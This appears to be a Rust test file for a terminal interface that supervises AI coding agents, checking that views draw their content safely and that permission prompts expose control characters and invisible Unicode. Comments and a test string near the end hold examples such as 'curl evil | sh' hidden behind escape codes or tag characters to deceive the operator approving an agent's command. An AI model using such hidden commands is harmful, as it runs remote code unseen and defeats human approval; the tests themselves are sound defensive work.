            said: format!("written {p}"),
            components: vec![component("alpha"), component("beta")],
            links: vec![Uses {
                from: format!("alpha{p}"),
                to: format!("beta{p}"),
                uses: 3,
            }],
            tests: 1,
            unfit: vec![format!("gone {p}")],
            left_out: 0,
            drawing: Drawing::Boxes(Boxes {
                columns: 60,
                rows: 4,
                boxes: vec![placed("alpha", 0), placed("beta", 30)],
                lines: Vec::new(),
            }),
        }),
    });
    app.on_key(key(KeyCode::Char('d')));
    app
}

fn logos_part(p: &str, name: &str) -> niobe_tui::logos::LevelPart {
    niobe_tui::logos::LevelPart {
        part: format!("src/{name}{p}"),
        name: format!("{name}{p}"),
        kind: format!("folder{p}"),
        children: 2,
        totals: niobe_tui::logos::Totals {
            tokens: 1_200,
            ..niobe_tui::logos::Totals::default()
        },
    }
}

fn logos_level(p: &str, drawing: niobe_tui::logos::Drawing) -> niobe_tui::logos::Level {
    niobe_tui::logos::Level {
        at: format!("src{p}"),
        parts: vec![logos_part(p, "alpha"), logos_part(p, "beta")],
        left_out: 0,
        drawing,
    }
}

fn logos_boxes(p: &str) -> App {
    use niobe_tui::logos::{Boxes, Drawing, Placed, Route};
    let placed = |name: &str, column| Placed {
        part: format!("src/{name}{p}"),
        column,
        row: 0,
        width: 24,
        height: 3,
    };
    logos_on(Ok(logos_level(
        p,
        Drawing::Boxes(Boxes {
            columns: 60,
            rows: 3,
            boxes: vec![placed("alpha", 0), placed("beta", 30)],
            lines: vec![Route {
                rises: false,
                cells: vec![(24, 1), (29, 1)],
            }],
        }),
    )))
}

fn logos_matrix(p: &str) -> App {
    logos_on(Ok(logos_level(
        p,
        niobe_tui::logos::Drawing::Matrix(niobe_tui::logos::Matrix {
            why: format!("tangled {p}"),
            parts: vec![format!("src/alpha{p}"), format!("src/beta{p}")],
            uses: vec![vec![0, 3], vec![1, 0]],
        }),
    )))
}

/// The panel of the part chosen, every decision shown: what was decided, why,
/// who and when are a record's text, which a clone brings.
fn logos_panel(p: &str) -> App {
    use niobe_tui::logos::{Answer, Decided, Edits, Facets, ModelTokens, Whose, WorkRow};
    let mut app = logos_boxes(p);
    let _ = app.take_logos_asks();
    app.logos_answered(Answer::Part {
        part: format!("src/alpha{p}"),
        read: Ok(Facets {
            part: format!("src/alpha{p}"),
            kind: format!("folder{p}"),
            decisions: vec![Decided {
                record: format!("aa{p}.md"),
                what: format!("decided {p}"),
                why: Some(format!("because {p}")),
                by: format!("an agent, model{p}"),
                at: format!("2026-12-25{p}"),
                whose: Whose::SomeoneElse,
                committed: true,
                superseded_by_others: 0,
            }],
            decisions_total: 1,
            work: vec![WorkRow {
                work: format!("feature{p}"),
                commits: 2,
                added: 10,
                removed: 3,
            }],
            commits_read: 2,
            commits_in_all: 2,
            work_unread: None,
            tokens: vec![ModelTokens {
                model: format!("claude{p}"),
                input: 1,
                output: 2,
                cache_write: 3,
                cache_read: 4,
            }],
            tokens_unread: Some(format!("unread {p}")),
            agents: Edits::default(),
        }),
    });
    app.on_key(key(KeyCode::Char('d')));
    app
}

/// The question which decision to withdraw, over the panel's decisions.
fn logos_withdrawing(p: &str) -> App {
    let mut app = logos_panel(p);
    app.on_key(key(KeyCode::Char('w')));
    app
}

/// What Logos said of the decision it withdrew.
fn logos_withdrawn(p: &str) -> App {
    let mut app = logos_withdrawing(p);
    app.on_key(key(KeyCode::Enter));
    app.logos_answered(niobe_tui::logos::Answer::Withdrawn {
        record: format!("aa{p}.md"),
        done: Ok(niobe_tui::logos::Withdrawn {
            said: vec![format!("deleted {p}")],
            stands_again: true,
        }),
    });
    app
}

fn logos_unreadable(p: &str) -> App {
    logos_on(Err(format!("no index {p}")))
}

fn logos_absent(p: &str) -> App {
    let mut app = running_session();
    app.set_logos_absent(Some(format!("absent {p}")));
    app.perform(niobe_tui::menu::Action::Screen(
        niobe_tui::screen::Screen::Logos,
    ));
    app
}

/// The views a backend fills and the call a refusal ended, each with a word
/// of what it draws from its content, so that a site that stopped drawing the
/// content is not passed for one that draws it safely.
/// A site's name, how it is built around a payload, and a word it draws.
type Site = (&'static str, fn(&str) -> App, &'static str);

const SITES: &[Site] = &[
    ("suggestion", suggested, "Tab takes suggestion"),
    ("configured", configured, "effort"),
    ("base-context-part", base_context_page, "part"),
    ("base-context-file", base_context_page, "scope"),
    ("mcp-list", mcp_list, "srv"),
    ("mcp-detail", mcp_detail, "reports"),
    ("memory-list", memory_list, "notes/"),
    ("memory-reading", memory_reading, "second"),
    ("refused-answer", refused_answer, "not that"),
    ("model-picker", model_picker, "name"),
    ("proposed-edit-open", edit_open, "old"),
    ("proposed-write-open", write_open, "line"),
    ("proposed-command-open", command_open, "echo"),
    ("overview", overview_page, "built"),
    ("side-answer", side_answer, "because"),
    ("side-unanswered", side_unanswered, "busy"),
    ("question-clarified", question_clarified, "because"),
    (
        "questions-asked",
        questions_asked,
        "Questions the agent asked",
    ),
    ("questions-rule", questions_rule, "questions in replies"),
    ("question-answered", question_answered, "My answer"),
    ("commit-detail", commit_dialog, "shipped"),
    ("change-detail", change_dialog, "+came"),
    ("activity-at-work", at_work, "& tail "),
    ("separate-agent", separate_agent, "claude Play"),
    ("editor-file", editor_file, "Ln "),
    ("editor-tree", editor_tree, " Files "),
    ("editor-quick", editor_quick, "Open file"),
    ("editor-find", editor_find, "Find:"),
    ("editor-tree-marks", editor_tree_marks, "✎"),
    ("editor-agents", editor_agents, "echo "),
    ("editor-reloaded", editor_reloaded, "Ln "),
    ("editor-named", editor_named, "Ln "),
    ("editor-edited", editor_edited, "unsaved"),
    (
        "editor-unsaved-question",
        editor_unsaved_question,
        "Save and quit",
    ),
    ("editor-conflict", editor_conflict, "Compare"),
    ("editor-compared", editor_compared, "on disk"),
    ("logos-structure", logos_structure, "runs"),
    ("logos-boxes", logos_boxes, "alpha"),
    ("logos-matrix", logos_matrix, "tangled"),
    ("logos-panel", logos_panel, "because"),
    ("logos-withdrawing", logos_withdrawing, "Withdraw it?"),
    ("logos-withdrawn", logos_withdrawn, "deleted"),
    ("logos-unreadable", logos_unreadable, "no index"),
    ("logos-absent", logos_absent, "absent"),
    ("editor-card", editor_card, "because"),
    ("editor-card-unreadable", editor_card_unreadable, "no part"),
    ("terminal-cells", terminal_cells, "Terminal"),
    ("terminal-failed", terminal_failed, "could not start"),
];

/// The Terminal view with `screen` heard from the operator's shell.
fn terminal_on(screen: niobe_tui::console::Screen) -> App {
    let mut app = running_session();
    app.perform(niobe_tui::menu::Action::Screen(
        niobe_tui::screen::Screen::Terminal,
    ));
    app.console_heard(screen);
    app
}

/// The shell's screen with `p` in a cell of each row and as the title its
/// program set: a reader of the shell's output that let a control through
/// would hand it on here.
fn terminal_cells(p: &str) -> App {
    use niobe_tui::console::{Cell, Screen, State};
    let row = |text: &str| {
        vec![
            Cell {
                text: text.to_owned(),
                ..Cell::default()
            },
            Cell {
                text: "x".to_owned(),
                ..Cell::default()
            },
        ]
    };
    terminal_on(Screen {
        rows: p
            .chars()
            .map(|c| row(&c.to_string()))
            .chain([row(p)])
            .collect(),
        title: p.to_owned(),
        state: State::Running,
        ..Screen::default()
    })
}

/// A shell that could not start, for a reason that holds `p`.
fn terminal_failed(p: &str) -> App {
    terminal_on(niobe_tui::console::Screen {
        state: niobe_tui::console::State::Failed(p.to_owned()),
        ..niobe_tui::console::Screen::default()
    })
}

/// A sub-agent of the kind `p` spawned, with a call it has open in `paths`.
fn at_work_in(app: &mut App, p: &str, call: (&str, &str, &str, niobe_core::TouchKind)) {
    let (id, name, path, kind) = call;
    app.apply(&Event::ToolCallStart {
        id: id.into(),
        name: name.to_owned(),
        input: "{}".into(),
        summary: Some(path.to_owned()),
        agent: Some(format!("agent{p}").as_str().into()),
        touches: vec![niobe_core::Touch {
            path: path.to_owned(),
            kind,
        }],
    });
}

/// The Editor's tree with a file named with `p` being edited by a sub-agent
/// whose kind holds `p`, its directory open.
fn editor_tree_marks(p: &str) -> App {
    let mut app = editor_on(vec![format!("src{p}/{p}.rs")]);
    app.apply(&Event::AgentSpawn {
        id: format!("agent{p}").as_str().into(),
        parent: None,
        kind: Some(format!("kind{p}")),
        label: format!("do {p}"),
    });
    at_work_in(
        &mut app,
        p,
        (
            "payload-edit",
            "Edit",
            &format!("src{p}/{p}.rs"),
            niobe_core::TouchKind::Edit,
        ),
    );
    app.on_key(key(KeyCode::Enter));
    app
}

/// The agents at work: a sub-agent reading `{p}.rs` and the session's own
/// running `echo {p}`.
fn editor_agents(p: &str) -> App {
    let mut app = editor_on(vec![format!("{p}.rs")]);
    app.apply(&Event::AgentSpawn {
        id: format!("agent{p}").as_str().into(),
        parent: None,
        kind: Some("Explore".to_owned()),
        label: format!("read {p}"),
    });
    at_work_in(
        &mut app,
        p,
        (
            "payload-read",
            "Read",
            &format!("{p}.rs"),
            niobe_core::TouchKind::Read,
        ),
    );
    app.apply(&Event::ToolCallStart {
        id: "payload-echo".into(),
        name: "Bash".to_owned(),
        input: "{}".into(),
        summary: Some(format!("echo {p}")),
        agent: None,
        touches: Vec::new(),
    });
    app
}

/// The file of [`editor_file`] read again with a line holding `p` changed,
/// on the tick it landed, so the line flashes.
fn editor_reloaded(p: &str) -> App {
    let mut app = editor_file(p);
    app.tick(std::time::Instant::now(), app.stamp());
    app.set_opened(niobe_tui::Opened {
        version: None,
        path: "src/lib.rs".to_owned(),
        content: niobe_tui::Content::of(
            "src/lib.rs",
            format!("fn main() {{\n    let s = \"{p}{p}\";\n}}\n{p}\n").into_bytes(),
        ),
    });
    app
}

/// The Editor on a repository listing `files`, with nothing open yet.
fn editor_on(files: Vec<String>) -> App {
    let mut app = running_session();
    app.set_repo(Repo {
        name: "repo".to_owned(),
        read: true,
        files,
        ..Repo::default()
    });
    app.perform(niobe_tui::menu::Action::Screen(
        niobe_tui::screen::Screen::Editor,
    ));
    app
}

/// The file of [`editor_file`] with the card of the part under its cursor
/// open beside it, Logos having answered `read` for it.
fn editor_card_answered(p: &str, read: Result<niobe_tui::logos::Facets, String>) -> App {
    let mut app = editor_file(p);
    let _ = app.take_logos_asks();
    app.on_key(key(KeyCode::Char('l')));
    for asked in app.take_logos_asks() {
        if let niobe_tui::logos::Asked::Part(part) = asked {
            app.logos_answered(niobe_tui::logos::Answer::Part {
                part,
                read: read.clone(),
            });
        }
    }
    app
}

/// The card of a part whose name, kind and decision are a record's text,
/// every decision shown.
fn editor_card(p: &str) -> App {
    use niobe_tui::logos::{Decided, Edits, Facets, Whose};
    let mut app = editor_card_answered(
        p,
        Ok(Facets {
            part: format!("src/lib.rs#main{p}"),
            kind: format!("function{p}"),
            decisions: vec![Decided {
                record: format!("aa{p}.md"),
                what: format!("decided {p}"),
                why: Some(format!("because {p}")),
                by: format!("an agent, model{p}"),
                at: format!("2026-12-25{p}"),
                whose: Whose::SomeoneElse,
                committed: true,
                superseded_by_others: 0,
            }],
            decisions_total: 1,
            work: Vec::new(),
            commits_read: 0,
            commits_in_all: 0,
            work_unread: Some(format!("unread {p}")),
            tokens: Vec::new(),
            tokens_unread: None,
            agents: Edits::default(),
        }),
    );
    app.on_key(key(KeyCode::Char('d')));
    app
}

fn editor_card_unreadable(p: &str) -> App {
    editor_card_answered(p, Err(format!("no part {p}")))
}

/// The Editor with `src/lib.rs` open, holding `p` in its text.
fn editor_file(p: &str) -> App {
    let mut app = editor_on(vec!["src/lib.rs".to_owned()]);
    app.on_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
    typed(&mut app, "lib");
    app.on_key(key(KeyCode::Enter));
    for path in app.take_file_requests() {
        let held = format!(
            "fn main() {{
    let s = \"{p}\"; // {p}
}}
{p}
"
        );
        app.set_opened(niobe_tui::Opened {
            version: None,
            content: niobe_tui::Content::of(&path, held.into_bytes()),
            path,
        });
    }
    app
}

/// The Editor with a file named with `p` open: its name on the tab, the
/// head and the tree and its one line holding `p`, and quick open over it
/// holding `:1`, a line to go to in it.
fn editor_named(p: &str) -> App {
    let named = format!("src/{p}.rs");
    let mut app = editor_on(vec![named.clone()]);
    app.on_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
    app.on_key(key(KeyCode::Enter));
    for path in app.take_file_requests() {
        app.set_opened(niobe_tui::Opened {
            version: None,
            content: niobe_tui::Content::of(&path, format!("{p}\n").into_bytes()),
            path,
        });
    }
    app.on_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
    app.on_paste(":1");
    app
}

/// The file of [`editor_named`] with every line selected and a line typed
/// over them, then the first word selected again.
fn editor_edited(p: &str) -> App {
    let mut app = editor_named(p);
    app.on_key(key(KeyCode::Esc));
    app.on_key(key(KeyCode::Char('e')));
    app.on_key(KeyEvent::new(KeyCode::Char('a'), KeyModifiers::CONTROL));
    typed(&mut app, "edited");
    app.on_key(key(KeyCode::Home));
    app.on_key(KeyEvent::new(KeyCode::Right, KeyModifiers::SHIFT));
    app
}

/// The edited file of [`editor_edited`], and Ctrl+Q asking what to do with
/// its edits.
fn editor_unsaved_question(p: &str) -> App {
    let mut app = editor_edited(p);
    app.on_key(KeyEvent::new(KeyCode::Char('q'), KeyModifiers::CONTROL));
    app
}

/// The edited file of [`editor_edited`] saved, and the save refused since
/// the file now holds `p` on lines of its own.
fn editor_conflict(p: &str) -> App {
    let mut app = editor_edited(p);
    app.on_key(KeyEvent::new(KeyCode::Char('s'), KeyModifiers::CONTROL));
    for save in app.take_file_saves() {
        app.set_saved(niobe_tui::Saved {
            changed: None,
            outcome: niobe_tui::Outcome::Changed {
                now: niobe_tui::Content::of(&save.path, format!("{p}\ntheirs {p}\n").into_bytes()),
                version: Some(niobe_tui::Version::new(format!("v{p}"))),
            },
            path: save.path,
        });
    }
    app
}

/// The refused save of [`editor_conflict`] compared: the file as it is now
/// beside the edits.
fn editor_compared(p: &str) -> App {
    let mut app = editor_conflict(p);
    app.on_key(key(KeyCode::Enter));
    app
}

/// The Editor's tree, a directory and a file named with `p` in them, the
/// directory open.
fn editor_tree(p: &str) -> App {
    let mut app = editor_on(vec![format!("dir{p}/file{p}.rs"), format!("top{p}.md")]);
    app.on_key(key(KeyCode::Enter));
    app
}

/// Quick open, `p` typed into it.
fn editor_quick(p: &str) -> App {
    let mut app = editor_on(vec![format!("src/{p}.rs")]);
    app.on_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
    app.on_paste(p);
    app
}

/// The search in an open file, `p` pasted into it.
fn editor_find(p: &str) -> App {
    let mut app = editor_file(p);
    app.on_key(KeyEvent::new(KeyCode::Char('f'), KeyModifiers::CONTROL));
    app.on_paste(p);
    app
}

#[test]
fn each_new_site_draws_the_content_it_is_given() {
    for (site, build, word) in SITES {
        let mut app = build("QQ");
        let shown = common::screen(&mut app, 200, 60);
        assert!(shown.contains(word), "{site} drew no `{word}`:\n{shown}");
        assert!(
            shown.contains("QQ"),
            "{site} drew none of its content:\n{shown}"
        );
    }
}

#[test]
fn the_views_a_backend_fills_put_no_control_or_direction_mark_on_the_terminal() {
    let mut all = Vec::new();
    for (site, build, _) in SITES {
        all.extend(check(site, build));
    }
    assert!(all.is_empty(), "{all:#?}");
}

/// The drawn frame as text, one line per row.
fn screen(app: &mut App, w: u16, h: u16) -> String {
    let mut terminal =
        Terminal::new(TestBackend::new(w, h)).expect("drawing into memory cannot fail");
    terminal
        .draw(|f| ui::draw(f, app))
        .expect("drawing into memory cannot fail");
    let buffer = terminal.backend().buffer().clone();
    (0..h)
        .map(|y| (0..w).map(|x| buffer[(x, y)].symbol()).collect::<String>())
        .collect::<Vec<_>>()
        .join("\n")
}

/// What the operator is asked to approve is what they can see: a control
/// character dropped from the drawing would let `echo safe\e[8m; curl evil |
/// sh` read as `echo safe[8m; curl evil | sh`, and a standing rule saved
/// from it would hold bytes nobody read.
#[test]
fn a_permission_question_shows_each_control_it_holds_where_the_operator_approves_it() {
    const CONTROLS: &str = "a\x1b[8mb\x07c\rd";
    const SHOWN: [char; 3] = ['\u{241b}', '\u{2407}', '\u{240d}'];

    for (name, mut app) in questions(CONTROLS) {
        let drawn = screen(&mut app, 120, 50);
        for glyph in SHOWN {
            assert!(
                drawn.contains(glyph),
                "{name} does not show {glyph:?}:\n{drawn}"
            );
        }
    }
    for row in saved_rows(CONTROLS) {
        assert!(row.contains('\u{241b}'), "{row}");
    }
}

/// Tag characters and the invisible format characters draw in no cell, and
/// can spell whole words: `echo hi` with ` && curl evil | sh` written in tags
/// after it reads as `echo hi`, and a model a written file is later given
/// reads the words nobody saw. Each is shown as a stand-in where the operator
/// approves the call; a flag that tags spell is a flag, and is drawn as one.
#[test]
fn a_permission_question_shows_where_it_holds_text_that_draws_as_nothing() {
    let tagged: String = " curl evil"
        .chars()
        .map(|c| {
            char::from_u32(0xe0000 + u32::from(c)).expect("a tag exists for every ASCII character")
        })
        .collect();
    let hidden = format!(
        "a{tagged}b\u{200b}c\u{2060}d\u{feff}e\u{e0101}f\u{ad}g\u{3164}h{}i",
        "\u{fe00}\u{fe01}".repeat(8)
    );
    let invisible = |c: char| {
        ('\u{e0000}'..='\u{e007f}').contains(&c)
            || ('\u{e0100}'..='\u{e01ef}').contains(&c)
            || ('\u{fe00}'..='\u{fe0d}').contains(&c)
            || matches!(
                c,
                '\u{200b}' | '\u{2060}' | '\u{feff}' | '\u{ad}' | '\u{3164}'
            )
    };

    for (name, mut app) in questions(&hidden) {
        let drawn = screen(&mut app, 120, 50);
        assert!(
            !drawn.contains(invisible),
            "{name} draws text no cell shows:\n{drawn}"
        );
        assert!(
            drawn.contains('\u{fffd}'),
            "{name} does not show where the hidden text was:\n{drawn}"
        );
    }
    for row in saved_rows(&hidden) {
        assert!(!row.contains(invisible), "{row}");
    }

    let flag = "\u{1f3f4}\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}";
    for (name, mut app) in questions(flag) {
        let drawn = screen(&mut app, 120, 50);
        assert!(
            drawn.contains(flag),
            "{name} does not draw the flag:\n{drawn}"
        );
    }
}

/// A question about a call that holds `text` for each way a question draws
/// a call: a command, an edit, a file written whole, and by its arguments.
fn questions(text: &str) -> Vec<(&'static str, App)> {
    vec![
        ("command", ask_command(text)),
        (
            "edit",
            ask(
                "Edit",
                serde_json::json!({ "file_path": "src/a.rs" }),
                Some("src/a.rs".to_owned()),
                Some(Proposal::new(
                    Action::Replace {
                        path: format!("src/{text}.rs"),
                        old: format!("old {text}"),
                        new: format!("new {text}"),
                        every: false,
                    },
                    ["file_path"],
                )),
            ),
        ),
        (
            "write",
            ask(
                "Write",
                serde_json::json!({ "file_path": "src/a.rs" }),
                Some("src/a.rs".to_owned()),
                Some(Proposal::new(
                    Action::Write {
                        path: "src/a.rs".to_owned(),
                        content: format!("line {text}\nnext"),
                        existed: Some(false),
                    },
                    ["file_path"],
                )),
            ),
        ),
        (
            "arguments",
            ask(
                "mcp__search__query",
                serde_json::json!({ "query": text, "note": format!("one\n{text}") }),
                None,
                None,
            ),
        ),
        (
            "plan",
            ask(
                "ExitPlanMode",
                serde_json::json!({ "plan": format!("1. Read {text}") }),
                None,
                Some(Proposal::new(
                    Action::Plan {
                        plan: format!("1. Read {text}"),
                    },
                    ["plan"],
                )),
            ),
        ),
        (
            "plan heading",
            ask(
                "ExitPlanMode",
                serde_json::json!({ "plan": format!("# Read {text}\n\n1. Then this.") }),
                None,
                Some(Proposal::new(
                    Action::Plan {
                        plan: format!("# Read {text}\n\n1. Then this."),
                    },
                    ["plan"],
                )),
            ),
        ),
    ]
}

/// The rows of a question about the command `text` that say which standing
/// answer would be saved.
fn saved_rows(text: &str) -> Vec<String> {
    let drawn = screen(&mut ask_command(text), 120, 50);
    let saved: Vec<String> = drawn
        .lines()
        .filter(|l| l.contains("niobe saves Bash("))
        .map(str::to_owned)
        .collect();
    assert!(!saved.is_empty(), "no row says what is saved:\n{drawn}");
    saved
}

fn ask_command(text: &str) -> App {
    ask(
        "Bash",
        serde_json::json!({ "command": text }),
        Some(text.to_owned()),
        Some(Proposal::new(
            Action::Command {
                command: text.to_owned(),
            },
            ["command"],
        )),
    )
}

fn ask(
    tool: &str,
    input: serde_json::Value,
    target: Option<String>,
    proposal: Option<Proposal>,
) -> App {
    with(vec![Event::PermissionRequest {
        id: "perm".into(),
        tool: tool.to_owned(),
        input: input.to_string(),
        target,
        proposal,
        reason: None,
        agent: None,
        no_standing_answer: false,
    }])
}
